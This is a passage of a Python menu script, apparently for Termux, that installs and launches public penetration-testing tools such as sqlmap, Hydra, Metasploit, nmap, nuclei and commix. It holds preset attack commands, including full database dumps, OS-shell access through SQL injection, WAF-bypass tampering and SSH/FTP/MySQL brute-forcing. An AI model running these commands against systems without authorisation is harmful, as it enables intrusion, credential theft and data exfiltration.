    print(f"  {G}[4]{D} POST form")
    print(f"  {G}[5]{D} From request file")
    print(f"  {G}[6]{D} Bypass WAF (tamper)")
    print(f"  {G}[7]{D} OS shell")
    print(f"  {G}[8]{D} Custom command")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1":
        u = ask("URL: "); _run(f'sqlmap -u "{u}" --batch')
    elif ch == "2":
        u = ask("URL: "); _run(f'sqlmap -u "{u}" --dbs --batch')
    elif ch == "3":
        u = ask("URL: "); _run(f'sqlmap -u "{u}" --dump-all --batch')
    elif ch == "4":
        u = ask("URL: "); d = ask("POST data: ")
        _run(f'sqlmap -u "{u}" --data="{d}" --batch')
    elif ch == "5":
        _run(f"sqlmap -r {ask('File: ')} --batch")
    elif ch == "6":
        u = ask("URL: "); t = ask("Tamper [space2comment]: ") or "space2comment"
        _run(f'sqlmap -u "{u}" --tamper={t} --batch')
    elif ch == "7":
        u = ask("URL: "); _run(f'sqlmap -u "{u}" --os-shell')
    elif ch == "8":
        _run(ask("Full command: "))

def tool_nmap():
    _simple_tool(
        "Nmap", "nmap", "pkg install -y nmap",
        [("nmap -F target.com", "quick scan"),
         ("nmap -p- target.com", "all ports"),
         ("nmap -sV target.com", "service detect"),
         ("nmap -A target.com", "aggressive"),
         ("nmap --script vuln target.com", "vuln scripts")],
        [("1", "Quick port scan", "nmap -F {target}", ["target"]),
         ("2", "Full port scan", "nmap -p- {target}", ["target"]),
         ("3", "Service + version", "nmap -sV {target}", ["target"]),
         ("4", "OS detection", "nmap -O {target}", ["target"]),
         ("5", "Aggressive scan", "nmap -A {target}", ["target"]),
         ("6", "Ping sweep subnet", "nmap -sn {subnet}", ["subnet"]),
         ("7", "Vuln scripts", "nmap --script vuln {target}", ["target"]),
         ("8", "Custom", "{cmd}", ["cmd"])])

def tool_wpscan():
    _header("WPSCAN • WORDPRESS VULN SCANNER")
    if not _has_cmd("wpscan"):
        print(f"{Y}[!]{D} WPScan not installed (needs Ruby, ~200MB).")
        if ask("Install now? (y/n): ").lower() == "y":
            _run("pkg install -y ruby && gem install wpscan --no-document")
        else:
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}wpscan --url http://site.com{D}            {Y}basic scan{D}")
    print(f"  {C}wpscan --url URL -e u{D}                  {Y}users{D}")
    print(f"  {C}wpscan --url URL -e ap{D}                 {Y}plugins{D}")
    print(f"  {C}wpscan --url URL -e at,ap,u{D}            {Y}everything{D}\n")
    print(f"  {G}[1]{D} Basic scan")
    print(f"  {G}[2]{D} Enumerate users")
    print(f"  {G}[3]{D} Enumerate plugins")
    print(f"  {G}[4]{D} Enumerate themes")
    print(f"  {G}[5]{D} Aggressive all")
    print(f"  {G}[6]{D} Custom command")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"wpscan --url {ask('URL: ')} --no-update")
    elif ch == "2": _run(f"wpscan --url {ask('URL: ')} -e u --no-update")
    elif ch == "3": _run(f"wpscan --url {ask('URL: ')} -e ap --no-update")
    elif ch == "4": _run(f"wpscan --url {ask('URL: ')} -e at --no-update")
    elif ch == "5": _run(f"wpscan --url {ask('URL: ')} -e at,ap,u --no-update")
    elif ch == "6": _run(ask("Full command: "))

def tool_hydra():
    _simple_tool(
        "Hydra", "hydra", "pkg install -y hydra",
        [("hydra -l user -P pass.txt ssh://IP", "SSH brute"),
         ("hydra -l user -P pass.txt ftp://IP", "FTP brute"),
         ("hydra -l root -P pass.txt IP mysql", "MySQL brute")],
        [("1", "SSH brute", "hydra -l {user} -P {wordlist} ssh://{ip}",
          ["user", "wordlist", "ip"]),
         ("2", "FTP brute", "hydra -l {user} -P {wordlist} ftp://{ip}",
          ["user", "wordlist", "ip"]),
         ("3", "MySQL brute", "hydra -l root -P {wordlist} {ip} mysql",
          ["wordlist", "ip"]),
         ("4", "HTTP basic auth",
          "hydra -l {user} -P {wordlist} {ip} http-get /admin",
          ["user", "wordlist", "ip"]),
         ("5", "Custom", "{cmd}", ["cmd"])])

def tool_metasploit():
    _header("METASPLOIT FRAMEWORK")
    print(f"{Y}[!]{D} Large download (~500MB+).")
    if not _has_cmd("msfconsole"):
        if ask("Install now? (y/n): ").lower() == "y":
            _run("pkg install -y unstable-repo && pkg install -y metasploit")
        else:
            return
    print(f"\n{BG}Quick commands (inside msfconsole):{D}\n")
    print(f"  {C}msfconsole{D}                    {Y}start framework{D}")
    print(f"  {C}search ms17_010{D}               {Y}find exploit{D}")
    print(f"  {C}use exploit/...{D}               {Y}select module{D}")
    print(f"  {C}show options{D}                  {Y}view fields{D}")
    print(f"  {C}set RHOSTS 1.2.3.4{D}            {Y}target{D}")
    print(f"  {C}set LHOST 5.6.7.8{D}             {Y}your IP{D}")
    print(f"  {C}run{D} / {C}exploit{D}                  {Y}launch{D}")
    print(f"  {C}sessions -i 1{D}                 {Y}interact{D}\n")
    if ask("Launch msfconsole now? (y/n): ").lower() == "y":
        _run("msfconsole")

def tool_dirsearch():
    _simple_tool(
        "Dirsearch", "dirsearch", "pip install dirsearch",
        [("dirsearch -u http://site.com", "basic"),
         ("dirsearch -u URL -e php,html", "with extensions")],
        [("1", "Basic scan", "dirsearch -u {url}", ["url"]),
         ("2", "With extensions", "dirsearch -u {url} -e php,html,js,aspx", ["url"]),
         ("3", "Custom wordlist", "dirsearch -u {url} -w {wordlist}", ["url", "wordlist"]),
         ("4", "Custom", "{cmd}", ["cmd"])])

def tool_subfinder():
    _header("SUBFINDER • SUBDOMAIN ENUM")
    if not _has_cmd("subfinder"):
        if not _install_go_tool("subfinder",
                "github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}subfinder -d site.com{D}                 {Y}basic{D}")
    print(f"  {C}subfinder -d site.com -o subs.txt{D}     {Y}save to file{D}")
    print(f"  {C}subfinder -d site.com -silent{D}         {Y}silent mode{D}\n")
    print(f"  {G}[1]{D} Basic scan")
    print(f"  {G}[2]{D} Save to file")
    print(f"  {G}[3]{D} Silent mode")
    print(f"  {G}[4]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"subfinder -d {ask('Domain: ')}")
    elif ch == "2": _run(f"subfinder -d {ask('Domain: ')} -o {ask('Output: ')}")
    elif ch == "3": _run(f"subfinder -d {ask('Domain: ')} -silent")
    elif ch == "4": _run(ask("Command: "))

def tool_gobuster():
    _header("GOBUSTER • DIR/DNS BRUTE")
    if not _has_cmd("gobuster"):
        if not _install_go_tool("gobuster", "github.com/OJ/gobuster/v3@latest"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}gobuster dir -u URL -w wordlist.txt{D}   {Y}dir brute{D}")
    print(f"  {C}gobuster dns -d site.com -w wl.txt{D}    {Y}dns brute{D}\n")
    print(f"  {G}[1]{D} Dir brute")
    print(f"  {G}[2]{D} DNS brute")
    print(f"  {G}[3]{D} Vhost brute")
    print(f"  {G}[4]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1":
        _run(f"gobuster dir -u {ask('URL: ')} -w {ask('Wordlist: ')}")
    elif ch == "2":
        _run(f"gobuster dns -d {ask('Domain: ')} -w {ask('Wordlist: ')}")
    elif ch == "3":
        _run(f"gobuster vhost -u {ask('URL: ')} -w {ask('Wordlist: ')}")
    elif ch == "4": _run(ask("Command: "))

def tool_nikto():
    _header("NIKTO • WEB SERVER SCANNER")
    if not _has_cmd("nikto"):
        print(f"{Y}[!]{D} Nikto not installed.")
        if ask("Install now? (y/n): ").lower() == "y":
            _run("pkg install -y perl git && "
                 "git clone https://github.com/sullo/nikto.git $HOME/nikto && "
                 "ln -sf $HOME/nikto/program/nikto.pl $PREFIX/bin/nikto && "
                 "chmod +x $HOME/nikto/program/nikto.pl")
        else:
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}nikto -h http://site.com{D}        {Y}basic{D}")
    print(f"  {C}nikto -h https://site.com -ssl{D}  {Y}SSL{D}\n")
    print(f"  {G}[1]{D} Basic scan")
    print(f"  {G}[2]{D} SSL scan")
    print(f"  {G}[3]{D} Custom port")
    print(f"  {G}[4]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"nikto -h {ask('URL: ')}")
    elif ch == "2": _run(f"nikto -h {ask('URL: ')} -ssl")
    elif ch == "3": _run(f"nikto -h {ask('Host: ')} -p {ask('Port: ')}")
    elif ch == "4": _run(ask("Command: "))

def tool_whatweb():
    _simple_tool(
        "WhatWeb", "whatweb", "pkg install -y whatweb",
        [("whatweb http://site.com", "basic"),
         ("whatweb -a 3 http://site.com", "aggressive")],
        [("1", "Basic", "whatweb {url}", ["url"]),
         ("2", "Aggressive", "whatweb -a 3 {url}", ["url"]),
         ("3", "Verbose", "whatweb -v {url}", ["url"]),
         ("4", "Custom", "{cmd}", ["cmd"])])

def tool_nuclei():
    _header("NUCLEI • FAST VULN SCANNER")
    if not _has_cmd("nuclei"):
        if not _install_go_tool("nuclei",
                "github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}nuclei -u http://site.com{D}          {Y}basic{D}")
    print(f"  {C}nuclei -u URL -severity high{D}       {Y}high only{D}")
    print(f"  {C}nuclei -u URL -t cves/{D}             {Y}CVE templates{D}")
    print(f"  {C}nuclei -l urls.txt{D}                 {Y}list of URLs{D}\n")
    print(f"  {G}[1]{D} Basic scan")
    print(f"  {G}[2]{D} High severity only")
    print(f"  {G}[3]{D} CVE templates")
    print(f"  {G}[4]{D} Scan URL list")
    print(f"  {G}[5]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"nuclei -u {ask('URL: ')}")
    elif ch == "2": _run(f"nuclei -u {ask('URL: ')} -severity high")
    elif ch == "3": _run(f"nuclei -u {ask('URL: ')} -t cves/")
    elif ch == "4": _run(f"nuclei -l {ask('URLs file: ')}")
    elif ch == "5": _run(ask("Command: "))

def tool_ffuf():
    _header("FFUF • FAST WEB FUZZER")
    if not _has_cmd("ffuf"):
        if not _install_go_tool("ffuf", "github.com/ffuf/ffuf/v2@latest"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}ffuf -u http://t.com/FUZZ -w wl.txt{D}       {Y}dir brute{D}")
    print(f"  {C}ffuf -u http://t.com/ -H \"Host: FUZZ.t.com\" -w wl.txt{D}  {Y}vhost{D}")
    print(f"  {C}ffuf -u http://t.com/api?p=FUZZ -w wl.txt{D}   {Y}param fuzz{D}\n")
    print(f"  {G}[1]{D} Directory fuzz")
    print(f"  {G}[2]{D} Vhost fuzz")
    print(f"  {G}[3]{D} Parameter fuzz")
    print(f"  {G}[4]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1":
        _run(f"ffuf -u {ask('URL (use FUZZ): ')} -w {ask('Wordlist: ')}")
    elif ch == "2":
        _run(f"ffuf -u {ask('URL (e.g. http://t.com/)')} -H \"Host: FUZZ.{ask('Domain: ')}\" -w {ask('Wordlist: ')}")
    elif ch == "3":
        _run(f"ffuf -u {ask('URL with FUZZ: ')} -w {ask('Wordlist: ')}")
    elif ch == "4": _run(ask("Command: "))

def tool_wfuzz():
    _header("WFUZZ • WEB FUZZER")
    if not _ensure_install("Wfuzz", "wfuzz", "pip install wfuzz"): return
    print(f"{BG}Examples:{D}")
    print(f"  {C}wfuzz -w wl.txt http://t.com/FUZZ{D}     {Y}dir fuzz{D}")
    print(f"  {C}wfuzz -w wl.txt -b cookie=val http://t.com/FUZZ{D}  {Y}with auth{D}\n")
    print(f"  {G}[1]{D} Directory fuzz")
    print(f"  {G}[2]{D} With cookie")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1":
        _run(f"wfuzz -w {ask('Wordlist: ')} {ask('URL with FUZZ: ')}")
    elif ch == "2":
        _run(f"wfuzz -w {ask('Wordlist: ')} -b {ask('Cookie: ')} {ask('URL with FUZZ: ')}")
    elif ch == "3": _run(ask("Command: "))

def tool_xsstrike():
    _header("XSSTRIKE • XSS SCANNER")
    if not _has_cmd("xsstrike"):
        print(f"{Y}[!]{D} XSStrike not installed.")
        if ask("Install now? (y/n): ").lower() != "y":
            return
        _run("pkg install -y git python && "
             "git clone https://github.com/s0md3v/XSStrike.git $HOME/XSStrike && "
             "cd $HOME/XSStrike && pip install -r requirements.txt")
        print(f"\n{Y}[i]{D} XSStrike is at $HOME/XSStrike/xsstrike.py")
        return
    print(f"{BG}Examples:{D}")
    print(f"  {C}xsstrike -u \"http://t.com/p.php?id=1\"{D}    {Y}scan URL{D}")
    print(f"  {C}xsstrike -u URL --crawl{D}                   {Y}crawl site{D}\n")
    print(f"  {G}[1]{D} Scan URL")
    print(f"  {G}[2]{D} Scan with crawl")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"python3 $HOME/XSStrike/xsstrike.py -u '{ask('URL: ')}'")
    elif ch == "2": _run(f"python3 $HOME/XSStrike/xsstrike.py -u '{ask('URL: ')}' --crawl")
    elif ch == "3": _run(ask("Command: "))

def tool_commix():
    _header("COMMIX • COMMAND INJECTION")
    if not _has_cmd("commix"):
        print(f"{Y}[!]{D} Commix not installed.")
        if ask("Install now? (y/n): ").lower() != "y":
            return
        _run("pkg install -y git python && "
             "git clone https://github.com/commixproject/commix.git $HOME/commix && "
             "ln -sf $HOME/commix/commix.py $PREFIX/bin/commix && "
             "chmod +x $HOME/commix/commix.py")
        return
    print(f"{BG}Examples:{D}")
    print(f"  {C}commix -u \"http://t.com/p.php?cmd=1\"{D}   {Y}scan URL{D}")
    print(f"  {C}commix --url=\"URL\" --data=\"cmd=1\"{D}      {Y}POST{D}\n")
    print(f"  {G}[1]{D} GET URL scan")
    print(f"  {G}[2]{D} POST form scan")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"python3 $HOME/commix/commix.py -u '{ask('URL: ')}'")
    elif ch == "2":
        u = ask("URL: "); d = ask("POST data: ")
        _run(f"python3 $HOME/commix/commix.py --url='{u}' --data='{d}'")
    elif ch == "3": _run(ask("Command: "))

def tool_theharvester():
    _header("THEHARVESTER • OSINT / EMAIL RECON")
    if not _ensure_install("theHarvester", "theHarvester",
                           "pip install theHarvester"): return
    print(f"{BG}Examples:{D}")
    print(f"  {C}theHarvester -d site.com -b google{D}    {Y}basic OSINT{D}")
    print(f"  {C}theHarvester -d site.com -b all{D}       {Y}all sources{D}\n")
    print(f"  {G}[1]{D} Google recon")
    print(f"  {G}[2]{D} All sources")
    print(f"  {G}[3]{D} Bing recon")
    print(f"  {G}[4]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"theHarvester -d {ask('Domain: ')} -b google")
    elif ch == "2": _run(f"theHarvester -d {ask('Domain: ')} -b all")
    elif ch == "3": _run(f"theHarvester -d {ask('Domain: ')} -b bing")
    elif ch == "4": _run(ask("Command: "))

def tool_wafw00f():
    _header("WAFW00F • WAF DETECTION")
    if not _ensure_install("WAFW00F", "wafw00f", "pip install wafw00f"): return
    print(f"{BG}Examples:{D}")
    print(f"  {C}wafw00f http://site.com{D}             {Y}detect WAF{D}")
    print(f"  {C}wafw00f -a http://site.com{D}          {Y}test all{D}\n")
    print(f"  {G}[1]{D} Basic detect")
    print(f"  {G}[2]{D} Test all signatures")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"wafw00f {ask('URL: ')}")
    elif ch == "2": _run(f"wafw00f -a {ask('URL: ')}")
    elif ch == "3": _run(ask("Command: "))

def tool_httpx():
    _header("HTTPX • HTTP TOOLKIT")
    if not _has_cmd("httpx"):
        if not _install_go_tool("httpx",
                "github.com/projectdiscovery/httpx/cmd/httpx@latest"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}httpx -u http://site.com{D}           {Y}probe URL{D}")
    print(f"  {C}httpx -l urls.txt -status-code{D}      {Y}bulk status{D}")
    print(f"  {C}httpx -l urls.txt -title{D}            {Y}grab titles{D}\n")
    print(f"  {G}[1]{D} Probe single URL")
    print(f"  {G}[2]{D} Bulk status codes")
    print(f"  {G}[3]{D} Grab titles")
    print(f"  {G}[4]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"httpx -u {ask('URL: ')}")
    elif ch == "2": _run(f"httpx -l {ask('URLs file: ')} -status-code")
    elif ch == "3": _run(f"httpx -l {ask('URLs file: ')} -title")
    elif ch == "4": _run(ask("Command: "))

def tool_proot():
    _header("PROOT LINUX (NON-ROOT)")
    if not _has_cmd("proot-distro"):
        if not _ensure_install("proot-distro", "proot-distro",
                               "pkg install -y proot-distro"):
            return
    print(f"{BG}Available distros:{D}")
    print(f"  {G}[1]{D} Install Kali       {C}proot-distro install kali{D}")
    print(f"  {G}[2]{D} Install Ubuntu     {C}proot-distro install ubuntu{D}")
    print(f"  {G}[3]{D} Install NetHunter  {C}proot-distro install kali-nethunter{D}")
    print(f"  {G}[4]{D} Login Kali         {C}proot-distro login kali{D}")
    print(f"  {G}[5]{D} Login Ubuntu       {C}proot-distro login ubuntu{D}")
    print(f"  {G}[6]{D} List distros       {C}proot-distro list{D}")
    print(f"  {G}[7]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run("proot-distro install kali")
    elif ch == "2": _run("proot-distro install ubuntu")
    elif ch == "3": _run("proot-distro install kali-nethunter")
    elif ch == "4": _run("proot-distro login kali")
    elif ch == "5": _run("proot-distro login ubuntu")
    elif ch == "6": _run("proot-distro list")
    elif ch == "7": _run(ask("Command: "))

# ============================================================
#   NEW TOOLS (v3.7) — Termux / Mobile / Non-Root
# ============================================================
def tool_waybackurls():
    _header("WAYBACKURLS • ARCHIVED URLs")
    if not _has_cmd("waybackurls"):
        if not _install_go_tool("waybackurls",
                "github.com/tomnomnom/waybackurls@latest"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}echo site.com | waybackurls{D}          {Y}basic{D}")
    print(f"  {C}echo site.com | waybackurls > urls.txt{D} {Y}save{D}\n")
    print(f"  {G}[1]{D} Basic")
    print(f"  {G}[2]{D} Save to file")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"echo {ask('Domain: ')} | waybackurls")
    elif ch == "2": _run(f"echo {ask('Domain: ')} | waybackurls > {ask('Output: ')}")
    elif ch == "3": _run(ask("Command: "))

def tool_gau():
    _header("GAU • GETALLURLS")
    if not _has_cmd("gau"):
        if not _install_go_tool("gau",
                "github.com/lc/gau/v2/cmd/gau@latest"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}gau site.com{D}                       {Y}basic{D}")
    print(f"  {C}gau --subs site.com{D}                {Y}include subs{D}\n")
    print(f"  {G}[1]{D} Basic")
    print(f"  {G}[2]{D} Include subdomains")
    print(f"  {G}[3]{D} Save to file")
    print(f"  {G}[4]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"gau {ask('Domain: ')}")
    elif ch == "2": _run(f"gau --subs {ask('Domain: ')}")
    elif ch == "3": _run(f"gau {ask('Domain: ')} > {ask('Output: ')}")
    elif ch == "4": _run(ask("Command: "))

def tool_dalfox():
    _header("DALFOX • XSS SCANNER (FAST)")
    if not _has_cmd("dalfox"):
        if not _install_go_tool("dalfox",
                "github.com/hahwul/dalfox/v2@latest"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}dalfox url http://t.com/?q=1{D}       {Y}scan URL{D}")
    print(f"  {C}dalfox pipe < urls.txt{D}             {Y}bulk scan{D}\n")
    print(f"  {G}[1]{D} Scan single URL")
    print(f"  {G}[2]{D} Bulk from file")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"dalfox url {ask('URL: ')}")
    elif ch == "2": _run(f"dalfox pipe < {ask('URLs file: ')}")
    elif ch == "3": _run(ask("Command: "))

def tool_arjun():
    _header("ARJUN • HTTP PARAMETER DISCOVERY")
    if not _ensure_install("Arjun", "arjun", "pip install arjun"): return
    print(f"{BG}Examples:{D}")
    print(f"  {C}arjun -u http://t.com/page.php{D}     {Y}GET params{D}")
    print(f"  {C}arjun -u URL -m POST{D}               {Y}POST params{D}\n")
    print(f"  {G}[1]{D} GET params")
    print(f"  {G}[2]{D} POST params")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"arjun -u {ask('URL: ')}")
    elif ch == "2": _run(f"arjun -u {ask('URL: ')} -m POST")
    elif ch == "3": _run(ask("Command: "))

def tool_paramspider():
    _header("PARAMSPIDER • PASSIVE PARAM RECON")
    if not _has_cmd("paramspider"):
        if not _ensure_install("ParamSpider", "paramspider",
                "pip install paramspider"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}paramspider -d site.com{D}            {Y}basic{D}")
    print(f"  {C}paramspider -d site.com --exclude woff,css{D} {Y}filter{D}\n")
    print(f"  {G}[1]{D} Basic")
    print(f"  {G}[2]{D} Exclude static files")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"paramspider -d {ask('Domain: ')}")
    elif ch == "2": _run(f"paramspider -d {ask('Domain: ')} --exclude woff,css,js,png,jpg")
    elif ch == "3": _run(ask("Command: "))

def tool_assetfinder():
    _header("ASSETFINDER • SUBDOMAIN/RELATED DOMAINS")
    if not _has_cmd("assetfinder"):
        if not _install_go_tool("assetfinder",
                "github.com/tomnomnom/assetfinder@latest"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}assetfinder site.com{D}                 {Y}basic{D}")
    print(f"  {C}assetfinder --subs-only site.com{D}     {Y}subs only{D}\n")
    print(f"  {G}[1]{D} Basic")
    print(f"  {G}[2]{D} Subs only")
    print(f"  {G}[3]{D} Save to file")
    print(f"  {G}[4]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"assetfinder {ask('Domain: ')}")
    elif ch == "2": _run(f"assetfinder --subs-only {ask('Domain: ')}")
    elif ch == "3": _run(f"assetfinder {ask('Domain: ')} > {ask('Output: ')}")
    elif ch == "4": _run(ask("Command: "))

def tool_amass():
    _header("AMASS • ATTACK SURFACE MAPPING")
    print(f"{Y}[!]{D} Amass is large (~200MB Go binary).")
    if not _has_cmd("amass"):
        if not _install_go_tool("amass",
                "github.com/owasp-amass/amass/v4/...@master"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}amass enum -d site.com{D}              {Y}basic enum{D}")
    print(f"  {C}amass enum -passive -d site.com{D}     {Y}passive only{D}\n")
    print(f"  {G}[1]{D} Basic enum")
    print(f"  {G}[2]{D} Passive only")
    print(f"  {G}[3]{D} Save to file")
    print(f"  {G}[4]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"amass enum -d {ask('Domain: ')}")
    elif ch == "2": _run(f"amass enum -passive -d {ask('Domain: ')}")
    elif ch == "3":
        _run(f"amass enum -d {ask('Domain: ')} -o {ask('Output: ')}")
    elif ch == "4": _run(ask("Command: "))

def tool_corsy():
    _header("CORSY • CORS MISCONFIG SCANNER")
    if not _has_cmd("corsy"):
        print(f"{Y}[!]{D} CORSY not installed.")
        if ask("Install now? (y/n): ").lower() != "y":
            return
        _run("pkg install -y git python && "
             "git clone https://github.com/s0md3v/Corsy.git $HOME/Corsy && "
             "cd $HOME/Corsy && pip install -r requirements.txt")
        return
    print(f"{BG}Examples:{D}")
    print(f"  {C}corsy -u http://t.com/page{D}          {Y}single URL{D}")
    print(f"  {C}corsy -i urls.txt{D}                  {Y}bulk{D}\n")
    print(f"  {G}[1]{D} Single URL")
    print(f"  {G}[2]{D} Bulk from file")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"python3 $HOME/Corsy/corsy.py -u {ask('URL: ')}")
    elif ch == "2": _run(f"python3 $HOME/Corsy/corsy.py -i {ask('URLs file: ')}")
    elif ch == "3": _run(ask("Command: "))

def tool_masscan():
    _header("MASSCAN • FAST PORT SCANNER")
    if not _ensure_install("Masscan", "masscan", "pkg install -y masscan"): return
    print(f"{BG}Examples:{D}")
    print(f"  {C}masscan 1.2.3.4 -p1-1000 --rate=1000{D}  {Y}scan{D}")
    print(f"  {C}masscan 1.2.3.4 -p80,443,22{D}           {Y}pick ports{D}\n")
    print(f"  {G}[1]{D} Fast port sweep")
    print(f"  {G}[2]{D} Specific ports")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1":
        _run(f"masscan {ask('IP: ')} -p1-1000 --rate={ask('rate [1000]: ') or 1000}")
    elif ch == "2":
        _run(f"masscan {ask('IP: ')} -p{ask('Ports: ')}")
    elif ch == "3": _run(ask("Command: "))

def tool_jaeles():
    _header("JAELES • WEB VULN SCANNER")
    if not _has_cmd("jaeles"):
        if not _install_go_tool("jaeles",
                "github.com/jaeles-project/jaeles@latest"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}jaeles scan -u http://t.com{D}         {Y}basic{D}")
    print(f"  {C}jaeles scan -s \"common\" -u URL{D}      {Y}common sigs{D}\n")
    print(f"  {G}[1]{D} Basic scan")
    print(f"  {G}[2]{D} Common signatures")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"jaeles scan -u {ask('URL: ')}")
    elif ch == "2": _run(f"jaeles scan -s \"common\" -u {ask('URL: ')}")
    elif ch == "3": _run(ask("Command: "))

def tool_hakrawler():
    _header("HAKRAWLER • FAST WEB CRAWLER")
    if not _has_cmd("hakrawler"):
        if not _install_go_tool("hakrawler",
                "github.com/hakluke/hakrawler@latest"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}echo http://t.com | hakrawler{D}       {Y}basic{D}")
    print(f"  {C}echo URL | hakrawler -d 3{D}           {Y}depth 3{D}\n")
    print(f"  {G}[1]{D} Basic")
    print(f"  {G}[2]{D} Depth 3")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"echo {ask('URL: ')} | hakrawler")
    elif ch == "2": _run(f"echo {ask('URL: ')} | hakrawler -d 3")
    elif ch == "3": _run(ask("Command: "))

def tool_gospider():
    _header("GOSPIDER • WEB SPIDER")
    if not _has_cmd("gospider"):
        if not _install_go_tool("gospider",
                "github.com/jaeles-project/gospider@latest"):
            return
    print(f"{BG}Examples:{D}")
    print(f"  {C}gospider -s http://t.com{D}           {Y}basic{D}")
    print(f"  {C}gospider -s URL -d 3{D}               {Y}depth 3{D}\n")
    print(f"  {G}[1]{D} Basic")
    print(f"  {G}[2]{D} Depth 3")
    print(f"  {G}[3]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"gospider -s {ask('URL: ')}")
    elif ch == "2": _run(f"gospider -s {ask('URL: ')} -d 3")
    elif ch == "3": _run(ask("Command: "))

def tool_dirb():
    _header("DIRB • WEB CONTENT SCANNER")
    if not _ensure_install("DIRB", "dirb", "pkg install -y dirb"): return
    print(f"{BG}Examples:{D}")
    print(f"  {C}dirb http://t.com{D}                  {Y}basic{D}")
    print(f"  {C}dirb http://t.com -X .php{D}          {Y}with ext{D}\n")
    print(f"  {G}[1]{D} Basic")
    print(f"  {G}[2]{D} With .php")
    print(f"  {G}[3]{D} Custom wordlist")
    print(f"  {G}[4]{D} Custom")
    print(f"  {R}[0]{D} Back\n")
    ch = ask("Select: ")
    if ch == "0" or not ch: return
    if ch == "1": _run(f"dirb {ask('URL: ')}")
    elif ch == "2": _run(f"dirb {ask('URL: ')} -X .php")
    elif ch == "3": _run(f"dirb {ask('URL: ')} {ask('Wordlist: ')}")
    elif ch == "4": _run(ask("Command: "))

def tool_waybackpack():
    _header("WAYBACKPACK • WAYBACK MACHINE ARCHIVE")
    if not _ensure_install("Waybackpack", "waybackpack",
                           "pip install waybackpack"): return
    print(f"{BG}Examples:{D}")
    print(f"  {C}waybackpack site.com -d out{D}       {Y}download all{D}")
    print(f"  {C}waybackpack site.com --list{D}       {Y}list URLs{D}\n")
    print(f"  {G}[1]{D} Download all")
    print(f"  {G}[2]{D} List URLs")
